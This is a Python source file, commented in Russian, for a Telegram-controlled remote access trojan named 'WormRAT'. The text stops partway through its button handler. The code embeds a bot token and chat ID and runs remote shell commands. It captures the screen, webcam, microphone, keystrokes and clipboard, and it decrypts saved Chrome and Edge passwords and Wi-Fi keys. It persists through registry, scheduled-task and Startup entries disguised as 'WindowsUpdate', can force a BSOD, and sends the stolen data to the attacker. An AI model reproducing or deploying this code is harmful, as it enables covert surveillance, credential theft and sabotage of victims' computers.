#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# Имплант WormRAT-TG — управление через Telegram-бота

import os
import sys
import time
import json
import io
import base64
import socket
import threading
import subprocess
import platform
import tempfile
import shutil
import sqlite3
import html
import urllib.request
import urllib.parse
import ctypes
import atexit
import ssl

_SSL_CTX = ssl._create_unverified_context()
ssl._create_default_https_context = ssl._create_unverified_context

# ============================================================
# НАСТРОЙКИ
# ============================================================
ТОКЕН = "9009218733:AAEq-I3r7ocBalOF7YKyO8b1d4oFt_6ghUc"
ЧАТ   = "8224529558"

ТАЙМАУТ_ОПРОСА = 25
API = f"https://api.telegram.org/bot{ТОКЕН}"

# ============================================================
# АНТИ-ОТЛАДКА
# ============================================================
def _анти_отладка():
    if os.environ.get("WORM_ANTIDEBUG", "0") != "1":
        return
    try:
        if ctypes.windll.kernel32.IsDebuggerPresent():
            os._exit(0)
        присутствует = ctypes.c_bool(False)
        ctypes.windll.kernel32.CheckRemoteDebuggerPresent(
            ctypes.windll.kernel32.GetCurrentProcess(),
            ctypes.byref(присутствует))
        if присутствует.value:
            os._exit(0)
    except Exception:
        pass

# ============================================================
# TELEGRAM HTTP
# ============================================================
def _tg_вызов(метод, параметры=None, файлы=None, ретраев=3):
    url = f"{API}/{метод}"
    последняя_ошибка = None
    for попытка in range(ретраев):
        try:
            if файлы:
                граница = "----worm" + os.urandom(8).hex()
                тело = b""
                for k, v in (параметры or {}).items():
                    тело += (f"--{граница}\r\n"
                             f"Content-Disposition: form-data; name=\"{k}\"\r\n\r\n"
                             f"{v}\r\n").encode()
                for k, (имя_файла, данные) in файлы.items():
                    тело += (f"--{граница}\r\n"
                             f"Content-Disposition: form-data; name=\"{k}\"; "
                             f"filename=\"{имя_файла}\"\r\n"
                             f"Content-Type: application/octet-stream\r\n\r\n").encode()
                    тело += данные + b"\r\n"
                тело += f"--{граница}--\r\n".encode()
                запрос = urllib.request.Request(url, data=тело,
                    headers={"Content-Type": f"multipart/form-data; boundary={граница}"})
            else:
                данные = urllib.parse.urlencode(параметры or {}).encode()
                запрос = urllib.request.Request(url, data=данные)
            with urllib.request.urlopen(запрос, timeout=60, context=_SSL_CTX) as r:
                return json.loads(r.read().decode())
        except Exception as e:
            последняя_ошибка = e
            if попытка < ретраев - 1:
                time.sleep(2 ** попытка)
    print(f"[!] _tg_вызов {метод}: {последняя_ошибка}")
    return {"ok": False, "error": str(последняя_ошибка)}

def tg_отправить(текст, клавиатура=None):
    p = {"chat_id": ЧАТ, "text": текст, "parse_mode": "HTML"}
    if клавиатура:
        p["reply_markup"] = json.dumps(клавиатура)
    return _tg_вызов("sendMessage", p)

def tg_отправить_фото(данные, подпись="", клавиатура=None):
    p = {"chat_id": ЧАТ, "caption": подпись, "parse_mode": "HTML"}
    if клавиатура:
        p["reply_markup"] = json.dumps(клавиатура)
    return _tg_вызов("sendPhoto", p, файлы={"photo": ("img.jpg", данные)})

def tg_отправить_аудио(данные, подпись="", клавиатура=None):
    p = {"chat_id": ЧАТ, "caption": подпись, "parse_mode": "HTML"}
    if клавиатура:
        p["reply_markup"] = json.dumps(клавиатура)
    return _tg_вызов("sendAudio", p, файлы={"audio": ("voice.wav", данные)})

def tg_отправить_документ(данные, имя, подпись="", клавиатура=None):
    p = {"chat_id": ЧАТ, "caption": подпись, "parse_mode": "HTML"}
    if клавиатура:
        p["reply_markup"] = json.dumps(клавиатура)
    return _tg_вызов("sendDocument", p, файлы={"document": (имя, данные)})

def tg_ответ_на_кнопку(cb_id, текст=""):
    return _tg_вызов("answerCallbackQuery",
                     {"callback_query_id": cb_id, "text": текст})

# ============================================================
# КЛАВИАТУРЫ — REPLY (внизу экрана)
# ============================================================
def rkb_главная():
    return {
        "keyboard": [
            [{"text": "📸 Скриншот"}, {"text": "📷 Вебка"}, {"text": "🎤 Звук"}],
            [{"text": "💻 Инфо"}, {"text": "📁 Файлы"}, {"text": "⌨️ Команда"}],
            [{"text": "🖥 CMD"}, {"text": "🖱 Управление"}, {"text": "🔑 Кейлоггер"}],
            [{"text": "⚙️ Система"}, {"text": "🌐 Сеть"}, {"text": "🎛 Эффекты"}],
            [{"text": "📋 Буфер"}, {"text": "🧹 Очистить"}, {"text": "🔄 Меню"}],
        ],
        "resize_keyboard": True,
        "is_persistent": True,
    }

# ============================================================
# КЛАВИАТУРЫ — INLINE
# ============================================================
def кб_назад():
    return {"inline_keyboard": [[{"text": "⬅️ Назад", "callback_data": "menu"}]]}

def кб_файлы():
    return {"inline_keyboard": [
        [{"text": "📂 Список", "callback_data": "ls"},
         {"text": "⬆️ Перейти", "callback_data": "cd"}],
        [{"text": "⬇️ Скачать", "callback_data": "download"},
         {"text": "⬆️ Загрузить", "callback_data": "upload"}],
        [{"text": "🗑 Удалить", "callback_data": "rm"},
         {"text": "📁 Создать папку", "callback_data": "mkdir"}],
        [{"text": "🖥 Диски", "callback_data": "drives"},
         {"text": "🔍 Поиск", "callback_data": "search"}],
        [{"text": "⬅️ Назад", "callback_data": "menu"}],
    ]}

def кб_система():
    return {"inline_keyboard": [
        [{"text": "🔒 Блок экрана", "callback_data": "lock_screen"},
         {"text": "🔄 Перезагрузка", "callback_data": "reboot"}],
        [{"text": "⏻ Выключение", "callback_data": "shutdown"},
         {"text": "❌ Отмена выключения", "callback_data": "cancel_shutdown"}],
        [{"text": "🖥 Выкл. монитор", "callback_data": "monitor_off"},
         {"text": "💿 Открыть CD", "callback_data": "cdrom_open"}],
        [{"text": "💀 BSOD", "callback_data": "bsod"},
         {"text": "🛏 Сон", "callback_data": "sleep"}],
        [{"text": "📌 Автозапуск x3", "callback_data": "persist"},
         {"text": "📌 Убрать автозапуск", "callback_data": "unpersist"}],
        [{"text": "📋 Список автозагрузки", "callback_data": "startup_list"},
         {"text": "🗑 Самоудаление", "callback_data": "uninstall"}],
        [{"text": "⬅️ Назад", "callback_data": "menu"}],
    ]}

def кб_сеть():
    return {"inline_keyboard": [
        [{"text": "Соединения", "callback_data": "netstat"},
         {"text": "Wi-Fi все", "callback_data": "wifi"}],
        [{"text": "Wi-Fi текущий", "callback_data": "wifi_current"},
         {"text": "IP-конфиг", "callback_data": "ipconfig"}],
        [{"text": "Браузеры", "callback_data": "browsers"},
         {"text": "Программы", "callback_data": "installed"}],
        [{"text": "👥 Пользователи", "callback_data": "users"},
         {"text": "🔌 Порты", "callback_data": "ports"}],
        [{"text": "⬅️ Назад", "callback_data": "menu"}],
    ]}

def кб_эффекты():
    return {"inline_keyboard": [
        [{"text": "💬 Окно-сообщение", "callback_data": "msg"},
         {"text": "🔊 Писк", "callback_data": "beep"}],
        [{"text": "🖼 Обои", "callback_data": "wallpaper"},
         {"text": "🌐 Открыть URL", "callback_data": "open_url"}],
        [{"text": "🔊 Громкость", "callback_data": "volume"},
         {"text": "🔆 Яркость", "callback_data": "brightness"}],
        [{"text": "🗣 Голос", "callback_data": "speak"}],
        [{"text": "⬅️ Назад", "callback_data": "menu"}],
    ]}

def кб_управление():
    return {"inline_keyboard": [
        [{"text": "🖱 ЛКМ", "callback_data": "mouse_click"},
         {"text": "🖱 ПКМ", "callback_data": "mouse_right"}],
        [{"text": "🔒 Блок мыши", "callback_data": "lock_mouse_on"},
         {"text": "🔓 Разблок", "callback_data": "lock_mouse_off"}],
        [{"text": "🔒 Блок клавы", "callback_data": "lock_kb_on"},
         {"text": "🔓 Разблок", "callback_data": "lock_kb_off"}],
        [{"text": "⌨️ Ввод текста", "callback_data": "kb_type"},
         {"text": "🖱 Движение", "callback_data": "mouse_move"}],
        [{"text": "⬅️ Назад", "callback_data": "menu"}],
    ]}

def кб_кейлоггер():
    return {"inline_keyboard": [
        [{"text": "▶️ Старт", "callback_data": "keylog_start"},
         {"text": "⏹ Стоп + получить", "callback_data": "keylog_stop"}],
        [{"text": "⬅️ Назад", "callback_data": "menu"}],
    ]}

def кб_буфер():
    return {"inline_keyboard": [
        [{"text": "📥 Получить", "callback_data": "clipboard_get"},
         {"text": "📤 Установить", "callback_data": "clipboard_set"}],
        [{"text": "🧹 Очистить", "callback_data": "clipboard_clear"}],
        [{"text": "⬅️ Назад", "callback_data": "menu"}],
    ]}

def кб_звук():
    return {"inline_keyboard": [
        [{"text": "5 сек", "callback_data": "audio_5"},
         {"text": "10 сек", "callback_data": "audio_10"},
         {"text": "30 сек", "callback_data": "audio_30"}],
        [{"text": "60 сек", "callback_data": "audio_60"},
         {"text": "✏️ Своё", "callback_data": "audio_custom"}],
        [{"text": "⬅️ Назад", "callback_data": "menu"}],
    ]}

def кб_cmd():
    return {"inline_keyboard": [
        [{"text": "📋 Список команд", "callback_data": "cmd_help"},
         {"text": "🖥 Открыть cmd", "callback_data": "cmd_open"}],
        [{"text": "⬅️ Назад", "callback_data": "menu"}],
    ]}

# ============================================================
# СОСТОЯНИЕ
# ============================================================
СОСТОЯНИЕ = {"ожидание": None, "путь_загрузки": None}

# ============================================================
# МОДУЛИ
# ============================================================
def определить_локальный_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        return s.getsockname()[0]
    except Exception:
        return "127.0.0.1"
    finally:
        s.close()

def инфо_о_пк():
    info = {
        "хост": socket.gethostname(),
        "пользователь": os.environ.get("USERNAME") or "неизвестно",
        "ос": platform.platform(),
        "архитектура": platform.machine(),
        "ядра": os.cpu_count(),
        "локальный_ip": определить_локальный_ip(),
    }
    try:
        import psutil
        vm = psutil.virtual_memory()
        info["озу_всего_мб"] = int(vm.total / 1048576)
        info["озу_свободно_мб"] = int(vm.available / 1048576)
        info["аптайм_сек"] = int(time.time() - psutil.boot_time())
    except Exception as e:
        info["ошибка"] = str(e)
    return info

def выполнить_команду(cmd):
    try:
        r = subprocess.run(cmd, shell=True, capture_output=True, timeout=60)
        return (r.stdout + r.stderr).decode("utf-8", "ignore")[:4000]
    except Exception as e:
        return f"Ошибка: {e}"

def выполнить_cmd(команда):
    """Выполняет команду через cmd.exe /c."""
    try:
        r = subprocess.run(
            ["cmd", "/c", команда],
            capture_output=True, timeout=60,
            creationflags=0x08000000)
        return (r.stdout + r.stderr).decode("cp866", "ignore")[:4000]
    except Exception as e:
        return f"Ошибка: {e}"

def открыть_cmd():
    """Открывает видимое окно cmd.exe на жертве."""
    try:
        subprocess.Popen("start cmd", shell=True)
        return "cmd открыт"
    except Exception as e:
        return f"Ошибка: {e}"

def сделать_скриншот():
    try:
        from PIL import ImageGrab
        im = ImageGrab.grab()
        buf = io.BytesIO()
        im.save(buf, format="JPEG", quality=85)
        return buf.getvalue()
    except Exception:
        return None

def сделать_фото_с_вебки():
    try:
        import cv2
        cap = cv2.VideoCapture(0)
        if not cap.isOpened():
            return None
        ok, frame = cap.read()
        cap.release()
        if not ok:
            return None
        ok, jpg = cv2.imencode(".jpg", frame)
        return jpg.tobytes() if ok else None
    except Exception:
        return None

def записать_звук(секунд=5, прогресс=None):
    """Записывает звук одним sd.rec + таймер прогресса (без щелчков)."""
    try:
        import sounddevice as sd
        import numpy as np
        import wave
        частота = 16000
        всего = int(секунд * частота)
        стоп = threading.Event()
        def таймер():
            for i in range(1, 21):
                if стоп.is_set():
                    break
                time.sleep(секунд / 20)
                if прогресс and not стоп.is_set():
                    процент = i * 5
                    полоса = "#" * (процент // 5) + "." * (20 - процент // 5)
                    прогресс(f"{полоса} {процент}%")
        threading.Thread(target=таймер, daemon=True).start()
        данные = sd.rec(всего, samplerate=частота, channels=1, dtype="int16")
        sd.wait()
        стоп.set()
        buf = io.BytesIO()
        with wave.open(buf, "wb") as w:
            w.setnchannels(1)
            w.setsampwidth(2)
            w.setframerate(частота)
            w.writeframes(данные.tobytes())
        return buf.getvalue()
    except Exception:
        return None

def список_файлов(путь=""):
    try:
        p = путь or os.getcwd()
        строки = []
        for e in os.scandir(p):
            st = e.stat()
            тип = "П" if e.is_dir() else "Ф"
            строки.append(f"{тип} {st.st_size:>10} {e.name}")
        return "\n".join(строки)[:4000]
    except Exception as e:
        return f"Ошибка: {e}"

def перейти_в_папку(путь):
    try:
        os.chdir(путь)
        return f"текущая папка: {os.getcwd()}"
    except Exception as e:
        return f"Ошибка: {e}"

def удалить_файл(путь):
    try:
        if os.path.isdir(путь):
            os.rmdir(путь)
        else:
            os.remove(путь)
        return "готово"
    except Exception as e:
        return f"Ошибка: {e}"

def создать_папку(путь):
    try:
        os.makedirs(путь, exist_ok=True)
        return "готово"
    except Exception as e:
        return f"Ошибка: {e}"

def скачать_файл(путь):
    try:
        with open(путь, "rb") as f:
            return f.read()
    except Exception:
        return None

def загрузить_файл(путь, данные):
    try:
        with open(путь, "wb") as f:
            f.write(данные)
        return "готово"
    except Exception as e:
        return f"Ошибка: {e}"

def поиск_файлов(маска, таймаут=30):
    try:
        результаты = []
        старт = time.time()
        for корень, _, файлы in os.walk("C:\\"):
            if time.time() - старт > таймаут:
                break
            for f in файлы:
                if маска.lower() in f.lower():
                    результаты.append(os.path.join(корень, f))
                    if len(результаты) >= 50:
                        return "\n".join(результаты)
        return "\n".join(результаты) if результаты else "не найдено"
    except Exception as e:
        return f"Ошибка: {e}"

def список_дисков():
    try:
        import string
        диски = []
        for буква in string.ascii_uppercase:
            путь = f"{буква}:\\"
            if os.path.exists(путь):
                try:
                    du = shutil.disk_usage(путь)
                    диски.append(f"{буква}: всего {du.total // 1073741824} GB, свободно {du.free // 1073741824} GB")
                except Exception:
                    диски.append(f"{буква}: (ошибка)")
        return "\n".join(диски) if диски else "нет дисков"
    except Exception as e:
        return f"Ошибка: {e}"

def клик_мыши(кнопка="левая"):
    try:
        вниз = 2 if кнопка == "левая" else 8
        вверх = 4 if кнопка == "левая" else 16
        ctypes.windll.user32.mouse_event(вниз, 0, 0, 0, 0)
        ctypes.windll.user32.mouse_event(вверх, 0, 0, 0, 0)
        return "готово"
    except Exception as e:
        return f"Ошибка: {e}"

def клик_правой():
    return клик_мыши("правая")

def двигать_мышь(x, y):
    try:
        ctypes.windll.user32.SetCursorPos(int(x), int(y))
        return f"мышь → {x},{y}"
    except Exception as e:
        return f"Ошибка: {e}"

def ввести_текст(текст):
    try:
        import keyboard
        keyboard.write(текст, delay=0.01)
        return "готово"
    except Exception as e:
        return f"Ошибка: {e}"

_блок_мыши = False
_блок_клавы = False
_хук_мыши_запущен = False
_хук_клавы_запущен = False

def _цикл_хука_мыши():
    global _блок_мыши, _хук_мыши_запущен
    try:
        from ctypes import wintypes as wt
        u = ctypes.windll.user32
        HP = ctypes.WINFUNCTYPE(ctypes.c_int, ctypes.c_int, wt.WPARAM, wt.LPARAM)
        def proc(code, w, l):
            if code == 0 and _блок_мыши:
                return 1
            return u.CallNextHookEx(0, code, w, l)
        mp = HP(proc)
        h = u.SetWindowsHookExW(14, mp, None, 0)
        msg = wt.MSG()
        while _блок_мыши:
            u.PeekMessageW(ctypes.byref(msg), 0, 0, 0, 1)
            time.sleep(0.01)
        u.UnhookWindowsHookEx(h)
    except Exception:
        pass
    _хук_мыши_запущен = False

def _цикл_хука_клавы():
    global _блок_клавы, _хук_клавы_запущен
    try:
        from ctypes import wintypes as wt
        u = ctypes.windll.user32
        HP = ctypes.WINFUNCTYPE(ctypes.c_int, ctypes.c_int, wt.WPARAM, wt.LPARAM)
        def proc(code, w, l):
            if code == 0 and _блок_клавы:
                return 1
            return u.CallNextHookEx(0, code, w, l)
        kp = HP(proc)
        h = u.SetWindowsHookExW(13, kp, None, 0)
        msg = wt.MSG()
        while _блок_клавы:
            u.PeekMessageW(ctypes.byref(msg), 0, 0, 0, 1)
            time.sleep(0.01)
        u.UnhookWindowsHookEx(h)
    except Exception:
        pass
    _хук_клавы_запущен = False

def блокировать_мышь(вкл):
    global _блок_мыши, _хук_мыши_запущен
    _блок_мыши = bool(вкл)
    if вкл and not _хук_мыши_запущен:
        _хук_мыши_запущен = True
        threading.Thread(target=_цикл_хука_мыши, daemon=True).start()
    return "готово"

def блокировать_клаву(вкл):
    global _блок_клавы, _хук_клавы_запущен
    _блок_клавы = bool(вкл)
    if вкл and not _хук_клавы_запущен:
        _хук_клавы_запущен = True
        threading.Thread(target=_цикл_хука_клавы, daemon=True).start()
    return "готово"

_кейлог_вкл = False
_кейлог_буфер = []
_кейлог_слушатель = None

def кейлог_старт():
    global _кейлог_вкл, _кейлог_буфер, _кейлог_слушатель
    if _кейлог_слушатель:
        return "уже запущен"
    try:
        from pynput import keyboard
        _кейлог_буфер = []
        _кейлог_вкл = True
        def на_нажатие(k):
            if not _кейлог_вкл:
                return False
            try:
                _кейлог_буфер.append(k.char)
            except AttributeError:
                _кейлог_буфер.append(f"[{k}]")
        _кейлог_слушатель = keyboard.Listener(on_press=на_нажатие)
        _кейлог_слушатель.start()
        return "готово"
    except Exception as e:
        return f"Ошибка: {e}"

def кейлог_стоп():
    global _кейлог_вкл, _кейлог_слушатель, _кейлог_буфер
    _кейлог_вкл = False
    if _кейлог_слушатель:
        try:
            _кейлог_слушатель.stop()
        except Exception:
            pass
        _кейлог_слушатель = None
    buf = "".join(_кейлог_буфер)
    _кейлог_буфер = []
    return buf

# ============================================================
# АВТОЗАГРУЗКА — 3 ЭТАПА
# ============================================================
def _путь_exe():
    if getattr(sys, "frozen", False):
        return sys.executable
    return os.path.abspath(sys.argv[0])

def _команда_запуска():
    if getattr(sys, "frozen", False):
        return f'"{sys.executable}"'
    return f'"{sys.executable}" "{os.path.abspath(sys.argv[0])}"'

def _папка_данных():
    п = os.path.join(os.environ.get("APPDATA") or tempfile.gettempdir(), "WormRAT")
    try:
        os.makedirs(п, exist_ok=True)
    except Exception:
        п = tempfile.gettempdir()
    return п

def автозапуск():
    exe_команда = _команда_запуска()
    результаты = []
    папка = _папка_данных()

    try:
        import winreg
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run",
            0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "WindowsUpdate", 0, winreg.REG_SZ, exe_команда)
        winreg.CloseKey(k)
        результаты.append("Run: ok")
    except Exception as e:
        результаты.append(f"Run: {e}")

    try:
        bat = os.path.join(папка, "task_run.bat")
        with open(bat, "w", encoding="utf-8") as f:
            f.write(f'@echo off\r\nstart "" {exe_команда}\r\n')
        subprocess.run(
            f'schtasks /Create /F /SC ONLOGON /TN "WindowsUpdateTask" /TR "{bat}"',
            shell=True, capture_output=True, timeout=15)
        результаты.append("Task: ok")
    except Exception as e:
        результаты.append(f"Task: {e}")

    try:
        startup = os.path.join(
            os.environ.get("APPDATA", ""),
            r"Microsoft\Windows\Start Menu\Programs\Startup")
        if os.path.isdir(startup):
            bat = os.path.join(startup, "WindowsUpdate.bat")
            with open(bat, "w", encoding="utf-8") as f:
                f.write(f'@echo off\r\nstart "" {exe_команда}\r\n')
            результаты.append("Startup: ok")
        else:
            результаты.append("Startup: нет папки")
    except Exception as e:
        результаты.append(f"Startup: {e}")

    return " | ".join(результаты)

def убрать_автозапуск():
    результаты = []
    папка = _папка_данных()
    try:
        import winreg
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run",
            0, winreg.KEY_SET_VALUE)
        winreg.DeleteValue(k, "WindowsUpdate")
        winreg.CloseKey(k)
        результаты.append("Run: удалено")
    except Exception as e:
        результаты.append(f"Run: {e}")

    try:
        subprocess.run(
            'schtasks /Delete /F /TN "WindowsUpdateTask"',
            shell=True, capture_output=True, timeout=15)
        результаты.append("Task: удалено")
    except Exception as e:
        результаты.append(f"Task: {e}")

    try:
        startup = os.path.join(
            os.environ.get("APPDATA", ""),
            r"Microsoft\Windows\Start Menu\Programs\Startup")
        bat = os.path.join(startup, "WindowsUpdate.bat")
        if os.path.exists(bat):
            os.remove(bat)
            результаты.append("Startup: удалено")
        else:
            результаты.append("Startup: нет файла")
    except Exception as e:
        результаты.append(f"Startup: {e}")

    try:
        bat = os.path.join(папка, "task_run.bat")
        if os.path.exists(bat):
            os.remove(bat)
    except Exception:
        pass

    return " | ".join(результаты)

def список_автозагрузки():
    результаты = []
    try:
        import winreg
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run",
            0, winreg.KEY_READ)
        i = 0
        while True:
            try:
                имя, знач, _ = winreg.EnumValue(k, i)
                результаты.append(f"Run: {имя} = {знач}")
                i += 1
            except OSError:
                break
        winreg.CloseKey(k)
    except Exception as e:
        результаты.append(f"Run: {e}")
    try:
        r = subprocess.run('schtasks /Query /TN "WindowsUpdateTask"',
                           shell=True, capture_output=True, timeout=15)
        результаты.append("Task: " + (r.stdout.decode("utf-8", "ignore")[:300] or "нет"))
    except Exception as e:
        результаты.append(f"Task: {e}")
    return "\n".join(результаты)[:4000]

# ============================================================
# УВЕДОМЛЕНИЯ
# ============================================================
_УВЕДОМЛЕНИЕ_ОТПРАВЛЕНО = False

def _уведомить_старт():
    global _УВЕДОМЛЕНИЕ_ОТПРАВЛЕНО
    if _УВЕДОМЛЕНИЕ_ОТПРАВЛЕНО:
        return
    _УВЕДОМЛЕНИЕ_ОТПРАВЛЕНО = True
    try:
        tg_отправить("🟢 <b>Жертва запустила RAT</b> 👆")
    except Exception:
        pass

def _уведомить_стоп():
    try:
        tg_отправить("🔴 <b>Жертва выключила RAT</b>")
    except Exception:
        pass

def _обработчик_выхода():
    _уведомить_стоп()

atexit.register(_обработчик_выхода)

# ============================================================
# СИСТЕМА
# ============================================================
def самоудаление():
    tg_отправить("🗑 Удаляюсь...")
    убрать_автозапуск()
    exe = _путь_exe()
    subprocess.Popen(
        f'cmd /c ping 127.0.0.1 -n 5 > nul & del /f /q "{exe}"',
        shell=True)
    os._exit(0)

def заблокировать_экран():
    ctypes.windll.user32.LockWorkStation()
    return "готово"

def выключить_пк():
    subprocess.run("shutdown /s /t 0", shell=True)
    return "готово"

def перезагрузить_пк():
    subprocess.run("shutdown /r /t 0", shell=True)
    return "готово"

def отменить_выключение():
    subprocess.run("shutdown /a", shell=True)
    return "готово"

def сон():
    subprocess.run("rundll32.exe powrprof.dll,SetSuspendState 0,1,0", shell=True)
    return "готово"

def выключить_монитор():
    ctypes.windll.user32.SendMessageW(0xFFFF, 0x0112, 0xF170, 2)
    return "готово"

def открыть_cd():
    ctypes.windll.winmm.mciSendStringW("set cdaudio door open", None, 0, None)
    return "готово"

def bsod():
    ctypes.windll.ntdll.RtlAdjustPrivilege(
        19, True, False, ctypes.byref(ctypes.c_bool()))
    ctypes.windll.ntdll.NtRaiseHardError(
        0xC000000E, 0, 0, 0, 6, ctypes.byref(ctypes.c_uint()))
    return "готово"

def netstat():
    r = subprocess.run(["netstat", "-ano"], capture_output=True, timeout=15)
    return r.stdout.decode("utf-8", "ignore")[:4000]

def ipconfig():
    r = subprocess.run(["ipconfig", "/all"], capture_output=True, timeout=15)
    return r.stdout.decode("utf-8", "ignore")[:4000]

def порты():
    try:
        r = subprocess.run(["netstat", "-ano"], capture_output=True, timeout=15)
        строки = [s for s in r.stdout.decode("utf-8", "ignore").splitlines() if "LISTENING" in s]
        return "\n".join(строки)[:4000] or "нет открытых портов"
    except Exception as e:
        return f"Ошибка: {e}"

def пользователи():
    try:
        r = subprocess.run(["net", "user"], capture_output=True, timeout=15)
        return r.stdout.decode("utf-8", "ignore")[:4000]
    except Exception as e:
        return f"Ошибка: {e}"

def wifi_профили():
    r = subprocess.run(["netsh", "wlan", "show", "profiles"],
                       capture_output=True, timeout=15)
    текст = r.stdout.decode("utf-8", "ignore")
    профили = []
    for строка in текст.splitlines():
        if "All User Profile" in строка or "Все профили" in строка:
            профили.append(строка.split(":")[-1].strip())
    результат = {}
    for p in профили:
        r2 = subprocess.run(["netsh", "wlan", "show", "profile", p, "key=clear"],
                            capture_output=True, timeout=15)
        t2 = r2.stdout.decode("utf-8", "ignore")
        for строка in t2.splitlines():
            if "Key Content" in строка or "Содержимое ключа" in строка:
                результат[p] = строка.split(":")[-1].strip()
    return json.dumps(результат, ensure_ascii=False)[:4000]

def wifi_текущий():
    r = subprocess.run(["netsh", "wlan", "show", "interfaces"],
                       capture_output=True, timeout=15)
    return r.stdout.decode("utf-8", "ignore")[:4000]

def браузеры():
    результаты = {}
    пути = {
        "chrome": os.path.expandvars(
            r"%LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Data"),
        "edge": os.path.expandvars(
            r"%LOCALAPPDATA%\Microsoft\Edge\User Data\Default\Login Data"),
    }
    for имя, путь in пути.items():
        if not os.path.exists(путь):
            continue
        try:
            tmp = tempfile.mktemp()
            shutil.copy2(путь, tmp)
            con = sqlite3.connect(tmp)
            cur = con.cursor()
            cur.execute(
                "SELECT origin_url, username_value, password_value FROM logins")
            строки = []
            for u, n, pw in cur.fetchall():
                пароль = ""
                try:
                    import win32crypt
                    пароль = win32crypt.CryptUnprotectData(pw, None, None, None, 0)[1].decode("utf-8", "ignore")
                except Exception:
                    пароль = "b64:" + base64.b64encode(pw).decode()
                строки.append({"url": u, "user": n, "pw": пароль})
            con.close()
            os.remove(tmp)
            результаты[имя] = строки
        except Exception as e:
            результаты[имя] = f"Ошибка: {e}"
    return json.dumps(результаты, ensure_ascii=False)[:4000]

def установленные_программы():
    import winreg
    результат = []
    for root, путь in [
        (winreg.HKEY_LOCAL_MACHINE,
         r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall"),
        (winreg.HKEY_LOCAL_MACHINE,
         r"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall"),
        (winreg.HKEY_CURRENT_USER,
         r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall"),
    ]:
        try:
            k = winreg.OpenKey(root, путь)
            i = 0
            while True:
                try:
                    sub = winreg.EnumKey(k, i)
                except OSError:
                    break
                i += 1
                try:
                    sk = winreg.OpenKey(k, sub)
                    имя, _ = winreg.QueryValueEx(sk, "DisplayName")
                    вер, _ = winreg.QueryValueEx(sk, "DisplayVersion")
                    результат.append(f"{имя} {вер}")
                    winreg.CloseKey(sk)
                except Exception:
                    continue
            winreg.CloseKey(k)
        except Exception:
            continue
    return "\n".join(результат)[:4000]

def показать_окно(текст):
    ctypes.windll.user32.MessageBoxW(0, текст, "Сообщение", 0x40)
    return "готово"

def писк():
    try:
        ctypes.windll.kernel32.Beep(200, 800)
    except Exception:
        pass
    return "готово"

def сменить_обои(путь):
    ctypes.windll.user32.SystemParametersInfoW(20, 0, путь, 3)
    return "готово"

def открыть_url(url):
    os.startfile(url)
    return "готово"

def сказать(текст):
    try:
        безопасный = текст.replace("'", "''")
        subprocess.run(
            f'powershell -Command "Add-Type -AssemblyName System.Speech; '
            f'$s = New-Object System.Speech.Synthesis.SpeechSynthesizer; '
            f'$s.Speak(\'{безопасный}\')"',
            shell=True, capture_output=True, timeout=30)
        return "готово"
    except Exception as e:
        return f"Ошибка: {e}"

def громкость(уровень=None):
    try:
        from ctypes import cast, POINTER
        from comtypes import CLSCTX_ALL
        from pycaw.pycaw import AudioUtilities, IAudioEndpointVolume
        devices = AudioUtilities.GetSpeakers()
        interface = devices.Activate(IAudioEndpointVolume._iid_, CLSCTX_ALL, None)
        volume = cast(interface, POINTER(IAudioEndpointVolume))
        if уровень is None:
            return f"громкость: {int(volume.GetMasterVolumeLevelScalar() * 100)}%"
        volume.SetMasterVolumeLevelScalar(float(уровень) / 100.0, None)
        return f"громкость: {уровень}%"
    except Exception as e:
        return f"Ошибка: {e}"

def яркость(уровень=None):
    try:
        import screen_brightness_control as sbc
        if уровень is None:
            return f"яркость: {sbc.get_brightness()}"
        sbc.set_brightness(int(уровень))
        return f"яркость: {уровень}%"
    except Exception as e:
        return f"Ошибка: {e}"

def получить_буфер():
    import win32clipboard
    win32clipboard.OpenClipboard()
    d = win32clipboard.GetClipboardData()
    win32clipboard.CloseClipboard()
    return str(d)[:4000]

def установить_буфер(текст):
    import win32clipboard
    win32clipboard.OpenClipboard()
    win32clipboard.EmptyClipboard()
    win32clipboard.SetClipboardText(текст)
    win32clipboard.CloseClipboard()
    return "готово"

def очистить_буфер():
    import win32clipboard
    win32clipboard.OpenClipboard()
    win32clipboard.EmptyClipboard()
    win32clipboard.CloseClipboard()
    return "готово"

# ============================================================
# ЗАПИСЬ ЗВУКА С ПРОГРЕССОМ
# ============================================================
def _записать_и_отправить(секунд):
    сообщение = tg_отправить(f"🎤 Запись {секунд} сек...\n0%")
    msg_id = сообщение.get("result", {}).get("message_id")
    def прогресс(текст):
        if msg_id:
            try:
                _tg_вызов("editMessageText", {
                    "chat_id": ЧАТ,
                    "message_id": msg_id,
                    "text": f"🎤 Запись {секунд} сек...\n{текст}",
                })
            except Exception:
                pass
    aud = записать_звук(секунд, прогресс=прогресс)
    if msg_id:
        try:
            _tg_вызов("deleteMessage", {"chat_id": ЧАТ, "message_id": msg_id})
        except Exception:
            pass
    if aud:
        tg_отправить_аудио(aud, f"🎤 {секунд} сек", rkb_главная())
    else:
        tg_отправить("❌ Не удалось записать звук", rkb_главная())

# ============================================================
# CALLBACK
# ============================================================
def обработать_кнопку(cb):
    данные = cb.get("data", "")
    cb_id = cb.get("id")
    tg_ответ_на_кнопку(cb_id)

    if данные == "menu":
        tg_отправить("🐛 <b>WormRAT</b>\nВыбери раздел:", rkb_главная())
        return
    if данные == "files":
        tg_отправить("📁 <b>Файлы</b>", кб_файлы())
        return
    if данные == "input":
        tg_отправить("🖱 <b>Управление</b>", кб_управление())
        return
    if данные == "keylog":
        tg_отправить("🔑 <b>Кейлоггер</b>", кб_кейлоггер())
        return
    if данные == "sysctl":
        tg_отправить("⚙️ <b>Система</b>", кб_система())
        return
    if данные == "net":
        tg_отправить("🌐 <b>Сеть</b>", кб_сеть())
        return
    if данные == "fx":
